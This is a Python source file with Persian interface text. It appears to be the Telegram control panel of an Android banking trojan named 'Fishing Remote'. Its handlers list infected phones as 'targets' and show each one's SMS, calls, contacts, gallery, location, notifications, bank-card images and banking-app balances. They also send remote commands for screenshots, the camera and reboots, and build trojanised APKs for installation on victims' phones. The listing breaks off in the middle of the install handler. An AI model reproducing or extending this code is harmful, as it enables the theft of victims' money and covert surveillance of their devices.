import io
import time
import hashlib
import logging
from contextlib import suppress

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ContextTypes
from telegram.error import BadRequest

from api_client import api
from config import ADMIN_ID, SERVER_URL
from keyboards import (
    main_menu_kb,
    targets_list_kb,
    target_view_kb,
    target_picker_kb,
    gallery_kb,
    gallery_photo_kb,
    gallery_cards_kb,
    cards_list_kb,
    cards_target_kb,
    card_view_kb,
    apk_menu_kb,
    templates_list_kb,
    template_view_kb,
    templates_build_kb,
    built_apks_kb,
    built_apk_view_kb,
    install_target_kb,
    filename_step_kb,
    caption_step_kb,
    caption_preview_kb,
    icon_step_kb,
    build_result_kb,
    build_error_kb,
    build_download_error_kb,
    build_send_error_kb,
    alerts_kb,
    security_kb,
    settings_kb,
    back_kb,
    back_home_kb,
    nav_kb,
    confirm_kb,
)
from formatters import (
    esc,
    fmt_target,
    fmt_target_short,
    fmt_card,
    fmt_photo,
    fmt_msg,
    fmt_stats,
    fmt_num,
    fmt_app,
    fmt_contact,
    fmt_screenshot,
    fmt_location,
    fmt_transaction,
    fmt_alert,
    fmt_notification,
    fmt_device_info,
    fmt_apk_view,
    fmt_template_view,
    fmt_build_caption,
    fmt_build_error,
    fmt_filename_preview,
    fmt_caption_preview,
    fmt_confirm,
    fmt_balance_line,
)

log = logging.getLogger(__name__)


# ==================== Helpers ====================

def is_admin(user_id):
    return user_id == ADMIN_ID


def make_package(name: str) -> str:
    ascii_name = name.encode("ascii", "ignore").decode()
    slug = "".join(c for c in ascii_name.lower() if c.isalnum())[:10]
    if not slug:
        slug = hashlib.md5(name.encode()).hexdigest()[:6]
    if slug[0].isdigit():
        slug = "a" + slug
    ts = int(time.time()) % 100000
    h = hashlib.md5(name.encode()).hexdigest()[:4]
    return f"com.fishing.{slug}{ts}{h}"


async def _safe_edit(q, text, **kwargs):
    """edit_message_text ولی خطای MessageNotModified رو ignore می‌کنه"""
    try:
        await q.edit_message_text(text, **kwargs)
    except BadRequest as e:
        if "not modified" not in str(e).lower():
            log.warning("edit_message_text: %s", e)


async def _pick_cb(section, tid):
    """callback مناسب برای سکشن"""
    mapping = {
        "sms": f"t:sms:{tid}",
        "calls": f"t:calls:{tid}",
        "gallery": f"t:gallery:{tid}",
        "camera": f"t:camera:{tid}",
        "location": f"t:location:{tid}",
        "contacts": f"t:contacts:{tid}",
        "apps": f"t:apps:{tid}",
        "bankapps": f"t:bankapps:{tid}",
    }
    return mapping.get(section, f"t:view:{tid}")


async def _get_targets_or_none(q):
    targets = await api.get_targets()
    if not isinstance(targets, list) or not targets:
        await _safe_edit(q, "📭 هیچ دستگاهی متصل نیست", reply_markup=back_home_kb())
        return None
    return targets


# ==================== Callback Dispatcher ====================

async def handle_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    try:
        await q.answer()
    except Exception:
        pass

    if not is_admin(q.from_user.id):
        try:
            await q.answer("⛔ دسترسی ندارید", show_alert=True)
        except Exception:
            pass
        return

    data = q.data or ""
    parts = data.split(":")
    section = parts[0] if parts else ""

    handlers = {
        "m":   handle_menu_section,
        "t":   handle_target_section,
        "p":   handle_picker_section,
        "g":   handle_gallery_section,
        "c":   handle_card_section,
        "a":   handle_apk_section,
        "b":   handle_build_section,
        "al":  handle_alerts_section,
        "sec": handle_security_section,
        "s":   handle_settings_section,
        "x":   handle_confirm_section,
    }

    h = handlers.get(section)
    if not h:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_home_kb())
        return

    try:
        await h(q, context, parts)
    except Exception as e:
        log.exception("callback %s error", data)
        with suppress(Exception):
            await _safe_edit(
                q,
                f"⚠️ خطا\n<code>{esc(str(e)[:200])}</code>",
                parse_mode="HTML",
                reply_markup=back_home_kb(),
            )


# ==================== Section: Menu (m:*) ====================

async def handle_menu_section(q, context, parts):
    if len(parts) < 2:
        await _safe_edit(q, "⚠️ منوی نامعتبر", reply_markup=back_kb())
        return
    action = parts[1]

    if action == "main":
        targets = await api.get_targets()
        unread = await api.get_unread_alerts()
        tc = len(targets) if isinstance(targets, list) else 0
        ac = len(unread) if isinstance(unread, list) else 0
        await _safe_edit(
            q,
            "🎯 <b>Fishing Remote v3.0</b>\n\nیکی از گزینه‌ها رو انتخاب کن:",
            parse_mode="HTML",
            reply_markup=main_menu_kb(tc, ac),
        )

    elif action == "targets":
        targets = await _get_targets_or_none(q)
        if targets is None:
            return
        await _safe_edit(
            q,
            f"🎯 <b>دستگاه‌ها ({len(targets)})</b>",
            parse_mode="HTML",
            reply_markup=targets_list_kb(targets),
        )

    elif action == "stats":
        stats = await api.get_stats()
        if not isinstance(stats, dict):
            await _safe_edit(q, "⚠️ خطا در دریافت آمار", reply_markup=back_home_kb())
            return
        await _safe_edit(
            q,
            fmt_stats(stats),
            parse_mode="HTML",
            reply_markup=nav_kb("m:stats"),
        )

    elif action == "balance":
        targets = await api.get_targets()
        if not isinstance(targets, list):
            targets = []
        total = sum(t.get("total_balance", 0) or 0 for t in targets)
        lines = ["💰 <b>موجودی دستگاه‌ها</b>", "━━━━━━━━━━━━━━━"]
        if not targets:
            lines.append("📭 دستگاهی نیست")
        else:
            for t in targets[:20]:
                lines.append(fmt_balance_line(t))
            lines.append("━━━━━━━━━━━━━━━")
            lines.append(f"<b>جمع کل:</b> {fmt_num(total)} ریال")
        await _safe_edit(
            q,
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=nav_kb("m:balance"),
        )

    elif action == "cards":
        cards = await api.get_all_cards()
        if not isinstance(cards, list) or not cards:
            await _safe_edit(q, "📭 کارتی نیست", reply_markup=back_home_kb())
            return
        await _safe_edit(
            q,
            f"💳 <b>کارت‌ها ({len(cards)})</b>",
            parse_mode="HTML",
            reply_markup=cards_list_kb(cards),
        )

    elif action == "alerts":
        alerts = await api.get_alerts()
        if not isinstance(alerts, list) or not alerts:
            await _safe_edit(q, "🔔 هیچ هشداری نیست", reply_markup=back_home_kb())
            return
        await _safe_edit(
            q,
            f"🔔 <b>هشدارها ({len(alerts)})</b>",
            parse_mode="HTML",
            reply_markup=alerts_kb(alerts),
        )

    elif action == "apk":
        await _safe_edit(
            q,
            "🔨 <b>مدیریت APK</b>\n\nیکی از گزینه‌ها رو انتخاب کن:",
            parse_mode="HTML",
            reply_markup=apk_menu_kb(),
        )

    elif action == "sec":
        await _safe_edit(
            q,
            "🛡️ <b>امنیت</b>\n\nعملیات امنیتی:",
            parse_mode="HTML",
            reply_markup=security_kb(),
        )

    elif action == "settings":
        await _safe_edit(
            q,
            "⚙️ <b>تنظیمات</b>",
            parse_mode="HTML",
            reply_markup=settings_kb(),
        )

    elif action == "help":
        text = (
            "❓ <b>راهنما</b>\n\n"
            "🔹 /targets — لیست دستگاه‌ها\n"
            "🔹 /stats — آمار کلی\n"
            "🔹 /balance — موجودی\n"
            "🔹 /cards — کارت‌ها\n"
            "🔹 /build — ساخت APK\n"
            "🔹 /cancel — لغو عملیات\n\n"
            "💡 از دکمه‌های منو استفاده کن!"
        )
        await _safe_edit(q, text, parse_mode="HTML", reply_markup=back_home_kb())

    elif action in ("sms", "calls", "gallery", "camera", "location", "contacts", "apps", "bankapps"):
        await _handle_picker_section(q, context, ["p", action, None], force_pick=True)

    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_home_kb())


# ==================== Section: Picker (p:*) ====================

async def handle_picker_section(q, context, parts):
    await _handle_picker_section(q, context, parts)


async def _handle_picker_section(q, context, parts, force_pick=False):
    if len(parts) < 2:
        return
    section = parts[1]
    tid = parts[2] if len(parts) > 2 and parts[2] is not None else None

    # اگر مستقیم tid داده شده
    if tid and not force_pick:
        cb = await _pick_cb(section, tid)
        parts2 = cb.split(":")
        await handle_target_section(q, context, parts2)
        return

    targets = await _get_targets_or_none(q)
    if targets is None:
        return

    if len(targets) == 1 and not force_pick:
        cb = await _pick_cb(section, targets[0]["id"])
        parts2 = cb.split(":")
        await handle_target_section(q, context, parts2)
        return

    await _safe_edit(
        q,
        f"🎯 <b>کدوم دستگاه؟</b>",
        parse_mode="HTML",
        reply_markup=target_picker_kb(section, targets),
    )


# ==================== Section: Target (t:*) ====================

async def handle_target_section(q, context, parts):
    if len(parts) < 3:
        await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
        return
    action = parts[1]
    tid = parts[2]

    # ---- View ----
    if action == "view":
        target = await api.get_target(tid)
        if not isinstance(target, dict) or target.get("error"):
            await _safe_edit(
                q,
                f"❌ دستگاه {tid} پیدا نشد",
                reply_markup=back_home_kb("m:targets"),
            )
            return

        # بررسی تعداد اپ‌های بانکی برای badge
        target_text = fmt_target(target)
        await _safe_edit(
            q,
            target_text,
            parse_mode="HTML",
            reply_markup=target_view_kb(tid),
        )

    # ---- Info ----
    elif action == "info":
        target = await api.get_target(tid)
        if not isinstance(target, dict) or target.get("error"):
            await _safe_edit(q, f"❌ دستگاه {tid} پیدا نشد", reply_markup=back_kb("m:targets"))
            return
        await _safe_edit(
            q,
            fmt_device_info(target),
            parse_mode="HTML",
            reply_markup=back_kb(f"t:view:{tid}"),
        )

    # ---- Balance ----
    elif action == "balance":
        target = await api.get_target(tid)
        if not isinstance(target, dict) or target.get("error"):
            await _safe_edit(q, "❌ دستگاه پیدا نشد", reply_markup=back_kb(f"t:view:{tid}"))
            return
        await _safe_edit(
            q,
            f"💰 موجودی: <b>{fmt_num(target.get('total_balance', 0))}</b> ریال",
            parse_mode="HTML",
            reply_markup=back_kb(f"t:view:{tid}"),
        )

    # ---- SMS ----
    elif action == "sms":
        data = await api.get_messages(tid, limit=15)
        msgs = data.get("data") if isinstance(data, dict) else data
        if not isinstance(msgs, list) or not msgs:
            await _safe_edit(
                q,
                "📭 پیامی نیست",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("📤 ارسال SMS جدید", callback_data=f"t:sms_new:{tid}")],
                    [InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:sms:{tid}"),
                     InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}")],
                ]),
            )
            return
        lines = [f"📩 <b>پیام‌ها ({len(msgs)})</b>", "━━━━━━━━━━━━━━━"]
        for m in msgs[:10]:
            lines.append(fmt_msg(m))
        await _safe_edit(
            q,
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📤 ارسال SMS جدید", callback_data=f"t:sms_new:{tid}")],
                [InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:sms:{tid}"),
                 InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}")],
            ]),
        )

    # ---- SMS New ----
    elif action == "sms_new":
        context.user_data["sms_target"] = tid
        context.user_data["sms_state"] = "input"
        await _safe_edit(
            q,
            "📤 <b>ارسال SMS جدید</b>\n\n"
            "شماره و متن پیام رو بفرست:\n"
            "مثال: <code>09121234567 سلام دوست من</code>",
            parse_mode="HTML",
            reply_markup=back_kb(f"t:view:{tid}"),
        )

    # ---- Cards ----
    elif action == "cards":
        cards = await api.get_cards(tid)
        if not isinstance(cards, list) or not cards:
            await _safe_edit(
                q,
                "💳 کارتی نیست",
                reply_markup=back_kb(f"t:view:{tid}"),
            )
            return
        await _safe_edit(
            q,
            f"💳 <b>کارت‌های دستگاه ({len(cards)})</b>",
            parse_mode="HTML",
            reply_markup=cards_target_kb(cards, tid),
        )

    # ---- Gallery ----
    elif action == "gallery":
        photos = await api.get_gallery(tid)
        if isinstance(photos, dict) and "data" in photos:
            photos = photos["data"]
        if not isinstance(photos, list) or not photos:
            await _safe_edit(
                q,
                "🖼️ گالری خالیه\n\n"
                "💡 از دکمه‌ی 「📥 دریافت جدید」 برای fetch استفاده کن",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("📥 دریافت گالری", callback_data=f"t:fetchgallery:{tid}")],
                    [InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:gallery:{tid}"),
                     InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}")],
                ]),
            )
            return
        await _safe_edit(
            q,
            f"🖼️ <b>گالری ({len(photos)})</b>",
            parse_mode="HTML",
            reply_markup=gallery_kb(photos, tid),
        )

    # ---- Gallery Cards Only ----
    elif action == "gallery_cards":
        photos = await api.get_gallery(tid, has_card=True)
        if isinstance(photos, dict) and "data" in photos:
            photos = photos["data"]
        if not isinstance(photos, list) or not photos:
            await _safe_edit(
                q,
                "💳 عکس کارت‌داری نیست",
                reply_markup=back_kb(f"t:gallery:{tid}"),
            )
            return
        await _safe_edit(
            q,
            f"💳 <b>عکس‌های کارت‌دار ({len(photos)})</b>",
            parse_mode="HTML",
            reply_markup=gallery_cards_kb(photos, tid),
        )

    # ---- Fetch Gallery ----
    elif action == "fetchgallery":
        await api.send_command(tid, "fetch_gallery")
        await _safe_edit(
            q,
            "📤 دستور دریافت گالری به دستگاه ارسال شد\n\n"
            "چند لحظه بعد دکمه‌ی 🔄 رو بزن",
            reply_markup=back_kb(f"t:gallery:{tid}"),
        )

    # ---- Bank Apps ----
    elif action == "bankapps":
        apps = await api.get_bank_apps(tid)
        if not isinstance(apps, list) or not apps:
            await _safe_edit(
                q,
                "🏦 اپ بانکی نصب نشده",
                reply_markup=back_kb(f"t:view:{tid}"),
            )
            return
        lines = [f"🏦 <b>اپ‌های بانکی ({len(apps)})</b>", "━━━━━━━━━━━━━━━"]
        for a in apps[:20]:
            lines.append(fmt_app(a))
        await _safe_edit(
            q,
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📥 دریافت مجدد", callback_data=f"t:fetchbank:{tid}")],
                [InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:bankapps:{tid}"),
                 InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}")],
            ]),
        )

    # ---- Fetch Bank Apps ----
    elif action == "fetchbank":
        await api.send_command(tid, "list_bank_apps")
        await _safe_edit(
            q,
            "📤 دستور دریافت اپ‌های بانکی ارسال شد",
            reply_markup=back_kb(f"t:bankapps:{tid}"),
        )

    # ---- Screenshot ----
    elif action == "screenshot":
        await api.send_command(tid, "take_screenshot")
        await _safe_edit(
            q,
            "📸 دستور اسکرین‌شات ارسال شد\n\n"
            "چند لحظه بعد دکمه‌ی 🔄 رو بزن",
            reply_markup=back_kb(f"t:view:{tid}"),
        )

    # ---- Location ----
    elif action == "location":
        loc = await api.get_location(tid)
        if not isinstance(loc, dict):
            await _safe_edit(q, "⚠️ خطا در دریافت موقعیت", reply_markup=back_kb(f"t:view:{tid}"))
            return
        buttons = []
        if loc.get("latitude") and loc.get("longitude"):
            buttons.append([InlineKeyboardButton(
                "🗺️ نمایش روی نقشه",
                url=f"https://maps.google.com/?q={loc['latitude']},{loc['longitude']}"
            )])
        buttons.append([
            InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:location:{tid}"),
            InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}"),
        ])
        await _safe_edit(
            q,
            fmt_location(loc),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(buttons),
        )

    # ---- Contacts ----
    elif action == "contacts":
        contacts = await api.get_contacts(tid)
        if not isinstance(contacts, list) or not contacts:
            await _safe_edit(q, "👥 مخاطبی نیست", reply_markup=back_kb(f"t:view:{tid}"))
            return
        lines = [f"👥 <b>مخاطب‌ها ({len(contacts)})</b>", "━━━━━━━━━━━━━━━"]
        for c in contacts[:20]:
            lines.append(fmt_contact(c))
        await _safe_edit(
            q,
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:contacts:{tid}"),
                 InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}")],
            ]),
        )

    # ---- Apps ----
    elif action == "apps":
        apps = await api.get_apps(tid)
        if not isinstance(apps, list) or not apps:
            await _safe_edit(q, "📦 اپی نصب نشده", reply_markup=back_kb(f"t:view:{tid}"))
            return
        lines = [f"📦 <b>اپ‌های نصب‌شده ({len(apps)})</b>", "━━━━━━━━━━━━━━━"]
        for a in apps[:20]:
            lines.append(fmt_app(a))
        await _safe_edit(
            q,
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📥 دریافت مجدد", callback_data=f"t:fetchapps:{tid}")],
                [InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:apps:{tid}"),
                 InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}")],
            ]),
        )

    # ---- Fetch Apps ----
    elif action == "fetchapps":
        await api.send_command(tid, "list_apps")
        await _safe_edit(
            q,
            "📤 دستور دریافت اپ‌ها ارسال شد",
            reply_markup=back_kb(f"t:apps:{tid}"),
        )

    # ---- Calls ----
    elif action == "calls":
        calls = await api.get_calls(tid)
        if not isinstance(calls, list) or not calls:
            await _safe_edit(q, "📞 تماسی نیست", reply_markup=back_kb(f"t:view:{tid}"))
            return
        lines = [f"📞 <b>تماس‌ها ({len(calls)})</b>", "━━━━━━━━━━━━━━━"]
        for c in calls[:15]:
            icon = "📥" if c.get("type") == "incoming" else "📤"
            lines.append(
                f"{icon} <code>{esc(c.get('phone_number', '?'))}</code> — "
                f"{c.get('duration', 0)}s"
            )
        await _safe_edit(
            q,
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:calls:{tid}"),
                 InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}")],
            ]),
        )

    # ---- Notifications ----
    elif action == "notifs":
        notifs = await api.get_notifications(tid)
        if not isinstance(notifs, list) or not notifs:
            await _safe_edit(q, "🔔 اعلانی نیست", reply_markup=back_kb(f"t:view:{tid}"))
            return
        lines = [f"🔔 <b>اعلان‌ها ({len(notifs)})</b>", "━━━━━━━━━━━━━━━"]
        for n in notifs[:15]:
            lines.append(fmt_notification(n))
        await _safe_edit(
            q,
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:notifs:{tid}"),
                 InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}")],
            ]),
        )

    # ---- Install APK ----
    elif action == "install":
        apks = await api.get_built_apks()
        if not isinstance(apks, list) or not apks:
            await _safe_edit(
                q,
                "📦 APKی ساخته نشده\n\n"
                "💡 اول از منوی APK یه APK بساز",
                reply_markup=back_kb(f"t:view:{tid}"),
            )
            return
        context.user_data["install_target"] = tid
        buttons = []
        for i, a in enumerate(apks[:10]):
            fn = (a.get("file_name") or "?")[:30]
            ver = a.get("version_name", "?")
            buttons.append([InlineKeyboardButton(
                f"📦 {fn} v{ver}",
                callback_data=f"a:do_install:{i}:{tid}"
            )])
        buttons.append([InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}")])
        await _safe_edit(
            q,
            f"📲 <b>انتخاب APK برای نصب</b>\n\nدستگاه: #{tid}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(buttons),
        )

    # ---- Reboot ----
    elif action == "reboot":
        await api.send_command(tid, "reboot")
        await _safe_edit(
            q,
            "🔄 دستور Reboot ارسال شد",
            reply_markup=back_kb(f"t:view:{tid}"),
        )

    # ---- Camera ----
    elif action == "camera":
        await api.send_command(tid, "take_camera")
        await _safe_edit(
            q,
            "📷 دستور عکس‌برداری با دوربین ارسال شد\n\n"
            "💡 دستگاه باید پشتیبانی کنه",
            reply_markup=back_kb(f"t:view:{tid}"),
        )

    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_kb(f"t:view:{tid}"))
      # ==================== Section: Gallery (g:*) ====================

async def handle_gallery_section(q, context, parts):
    if len(parts) < 3:
        await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
        return
    action = parts[1]
    ident = parts[2]

    if action == "photo":
        # عکس رو از URL سرور به تلگرام بفرست
        try:
            pid = int(ident)
        except ValueError:
            await _safe_edit(q, "⚠️ شناسه نامعتبر", reply_markup=back_home_kb())
            return

        photo = await api.get_photo(pid)
        photo_url = api.photo_url(pid)

        # caption
        caption = fmt_photo(photo) if isinstance(photo, dict) else f"🖼️ #{pid}"

        # کیبورد
        tid = photo.get("target_id", 0) if isinstance(photo, dict) else 0
        kb = gallery_photo_kb(photo if isinstance(photo, dict) else {}, tid)

        # پیام نهایی
        try:
            # حذف پیام قدیمی
            with suppress(Exception):
                await q.message.delete()
            await q.message.reply_photo(
                photo=photo_url,
                caption=caption[:1024],
                parse_mode="HTML",
                reply_markup=kb,
            )
        except Exception as e:
            log.warning("send photo failed: %s", e)
            await _safe_edit(
                q,
                f"🖼️ <b>عکس #{pid}</b>\n\n🌐 <a href=\"{photo_url}\">مشاهده عکس</a>",
                parse_mode="HTML",
                reply_markup=kb,
                disable_web_page_preview=False,
            )

    elif action == "cards":
        # گرید فقط کارت‌دارها — ident = target_id
        tid = ident
        photos = await api.get_gallery(tid, has_card=True)
        if isinstance(photos, dict) and "data" in photos:
            photos = photos["data"]
        if not isinstance(photos, list) or not photos:
            await _safe_edit(q, "💳 عکس کارت‌داری نیست", reply_markup=back_kb(f"t:gallery:{tid}"))
            return
        await _safe_edit(
            q,
            f"💳 <b>عکس‌های کارت‌دار ({len(photos)})</b>",
            parse_mode="HTML",
            reply_markup=gallery_cards_kb(photos, tid),
        )

    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_home_kb())


# ==================== Section: Card (c:*) ====================

async def handle_card_section(q, context, parts):
    if len(parts) < 3:
        await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_home_kb())
        return
    action = parts[1]
    cid = parts[2]

    if action == "view":
        card = await api.get_card(cid)
        if not isinstance(card, dict) or card.get("error"):
            await _safe_edit(q, f"❌ کارت {cid} پیدا نشد", reply_markup=back_home_kb("m:cards"))
            return
        text = (
            f"{fmt_card(card)}\n"
            f"━━━━━━━━━━━━━━━\n"
            f"🆔 <code>{card.get('id', '?')}</code>\n"
            f"👤 Target: #{card.get('target_id', '?')}\n"
            f"📊 اطمینان: {int((card.get('confidence', 0) or 0) * 100)}%"
        )
        await _safe_edit(
            q,
            text,
            parse_mode="HTML",
            reply_markup=card_view_kb(card),
        )
    else:
        await _safe_edit(q, "⚠️ اکشن ناشناخته", reply_markup=back_home_kb())


# ==================== Section: APK (a:*) ====================

async def handle_apk_section(q, context, parts):
    if len(parts) < 2:
        await _safe_edit(q, "⚠️ منوی نامعتبر", reply_markup=back_home_kb())
        return
    action = parts[1]

    # ---- Menu ----
    if action == "menu":
        await _safe_edit(
            q,
            "🔨 <b>مدیریت APK</b>",
            parse_mode="HTML",
            reply_markup=apk_menu_kb(),
        )

    # ---- Upload Help ----
    elif action == "upload_help":
        await _safe_edit(
            q,
            "📤 <b>آپلود Template</b>\n\n"
            "فایل APK رو همینجا بفرست تا به عنوان قالب ذخیره بشه",
            parse_mode="HTML",
            reply_markup=back_kb("a:menu"),
        )

    # ---- Templates List ----
    elif action == "tpl_list":
        templates = await api.get_templates()
        if not isinstance(templates, list) or not templates:
            await _safe_edit(
                q,
                "📋 قالبی نیست\n\n💡 یه فایل APK بفرست تا قالب بشه",
                reply_markup=back_kb("a:menu"),
            )
            return
        await _safe_edit(
            q,
            f"📋 <b>قالب‌ها ({len(templates)})</b>",
            parse_mode="HTML",
            reply_markup=templates_list_kb(templates),
        )

    # ---- Template View ----
    elif action == "tpl_view":
        if len(parts) < 3:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_kb("a:tpl_list"))
            return
        try:
            tid = int(parts[2])
        except ValueError:
            await _safe_edit(q, "⚠️ شناسه نامعتبر", reply_markup=back_kb("a:tpl_list"))
            return

        templates = await api.get_templates()
        template = None
        if isinstance(templates, list):
            for t in templates:
                if t.get("id") == tid:
                    template = t
                    break

        if not template:
            await _safe_edit(q, "❌ قالب پیدا نشد", reply_markup=back_kb("a:tpl_list"))
            return

        await _safe_edit(
            q,
            fmt_template_view(template),
            parse_mode="HTML",
            reply_markup=template_view_kb(tid),
        )

    # ---- Build Start ----
    elif action == "build_start":
        templates = await api.get_templates()
        if not isinstance(templates, list) or not templates:
            await _safe_edit(
                q,
                "📋 قالبی نیست\n\n💡 یه فایل APK بفرست تا قالب بشه",
                reply_markup=back_kb("a:menu"),
            )
            return
        await _safe_edit(
            q,
            "🔨 <b>Build APK</b>\n\nقالب رو انتخاب کن:",
            parse_mode="HTML",
            reply_markup=templates_build_kb(templates),
        )

    # ---- Build with Template ----
    elif action == "build_tpl":
        if len(parts) < 3:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_kb("a:build_start"))
            return
        try:
            tid = int(parts[2])
        except ValueError:
            await _safe_edit(q, "⚠️ شناسه نامعتبر", reply_markup=back_kb("a:build_start"))
            return

        templates = await api.get_templates()
        template = None
        if isinstance(templates, list):
            for t in templates:
                if t.get("id") == tid:
                    template = t
                    break

        if not template:
            await _safe_edit(q, "❌ قالب پیدا نشد", reply_markup=back_kb("a:build_start"))
            return

        # ذخیره template در context
        context.user_data["build"] = {
            "template": template.get("name"),
            "template_id": tid,
        }
        context.user_data["build_state"] = "name"
        context.user_data.pop("last_build", None)

        await _safe_edit(
            q,
            f"🔨 <b>Build APK</b>\n\n"
            f"📋 قالب: <b>{esc(template.get('name', '?'))}</b>\n\n"
            f"<b>مرحله ۱ از ۴</b> — اسم برنامه؟\n"
            f"(1 تا 40 کاراکتر)\n\n"
            f"💡 مثال: <code>بازی من</code>",
            parse_mode="HTML",
            reply_markup=back_kb("a:build_start"),
        )

    # ---- Built List ----
    elif action == "built_list":
        apks = await api.get_built_apks()
        if not isinstance(apks, list) or not apks:
            await _safe_edit(
                q,
                "📦 APKی ساخته نشده\n\n💡 از 🔨 Build APK استفاده کن",
                reply_markup=back_kb("a:menu"),
            )
            return
        context.user_data["apk_cache"] = apks
        await _safe_edit(
            q,
            f"📦 <b>APKهای ساخته‌شده ({len(apks)})</b>",
            parse_mode="HTML",
            reply_markup=built_apks_kb(apks),
        )

    # ---- Built View ----
    elif action == "built_view":
        if len(parts) < 3:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_kb("a:built_list"))
            return
        try:
            idx = int(parts[2])
        except ValueError:
            await _safe_edit(q, "⚠️ شناسه نامعتبر", reply_markup=back_kb("a:built_list"))
            return

        apks = context.user_data.get("apk_cache")
        if not apks or idx >= len(apks):
            apks = await api.get_built_apks()
            context.user_data["apk_cache"] = apks
        if not apks or idx >= len(apks):
            await _safe_edit(q, "❌ APK پیدا نشد", reply_markup=back_kb("a:built_list"))
            return

        apk = apks[idx]
        fn = apk.get("file_name") or apk.get("filename") or "?"

        text = (
            f"{fmt_apk_view(apk, idx)}\n"
            f"━━━━━━━━━━━━━━━\n"
            f"📅 {esc(str(apk.get('created_at', '?')))}"
        )
        if apk.get("caption"):
            text += f"\n\n💬 <b>Caption ذخیره‌شده:</b>\n<code>{esc(apk['caption'][:200])}</code>"

        await _safe_edit(
            q,
            text,
            parse_mode="HTML",
            reply_markup=built_apk_view_kb(idx, fn),
        )

    # ---- Download APK ----
    elif action == "dl":
        if len(parts) < 3:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_kb("a:built_list"))
            return
        try:
            idx = int(parts[2])
        except ValueError:
            await _safe_edit(q, "⚠️ شناسه نامعتبر", reply_markup=back_kb("a:built_list"))
            return

        apks = context.user_data.get("apk_cache")
        if not apks:
            apks = await api.get_built_apks()
        if not apks or idx >= len(apks):
            await _safe_edit(q, "❌ APK پیدا نشد", reply_markup=back_kb("a:built_list"))
            return

        apk = apks[idx]
        fn = apk.get("file_name") or "?"

        msg = await q.message.reply_text("📥 در حال دانلود...")
        blob = await api.download_apk(fn)
        if not blob:
            await msg.edit_text(
                f"❌ دانلود ناموفق\n\n"
                f"🌐 آدرس مستقیم: {api.download_apk_url(fn)}",
                disable_web_page_preview=True,
            )
            return

        caption = fmt_build_caption(
            apk.get("brand_name") or apk.get("app_name") or "Game",
            fn,
            len(blob),
            apk.get("package_name", "?"),
        ) if False else f"📦 <b>{esc(fn)}</b>\n📏 {len(blob) // 1024} KB"

        try:
            await q.message.reply_document(
                document=io.BytesIO(blob),
                filename=fn,
                caption=caption[:1024],
                parse_mode="HTML",
            )
            await msg.delete()
        except Exception as e:
            await msg.edit_text(f"❌ ارسال ناموفق: {str(e)[:200]}")

    # ---- Install ----
    elif action == "install":
        if len(parts) < 3:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_kb("a:built_list"))
            return
        try:
            idx = int(parts[2])
        except ValueError:
            await _safe_edit(q, "⚠️ شناسه نامعتبر", reply_markup=back_kb("a:built_list"))
            return

        targets = await _get_targets_or_none(q)
        if targets is None:
            return

        await _safe_edit(
            q,
            "📲 <b>انتخاب دستگاه</b>\n\nکدوم دستگاه APK رو نصب کنه؟",
            parse_mode="HTML",
            reply_markup=install_target_kb(idx, targets),
        )

    # ---- Do Install ----
    elif action == "do_install":
        if len(parts) < 4:
            await _safe_edit(q, "⚠️ پارامتر نامعتبر", reply_markup=back_kb("a:built_list"))
            return
        try:
            idx = int(parts[2])
            target_id = int(parts[3])
        except ValueError:
            await _safe_edit(q, "⚠️ شناسه نامعتبر", reply_markup=back_kb("a:built_list"))
            return

        apks = context.user_data.get("apk_cache")
        if not apks:
            apks = await api.get_built_apks()
        if not apks or idx >= len(apks):
            await _safe_edit(q, "❌ APK پیدا نشد", reply_markup=back_kb("a:built_list"))
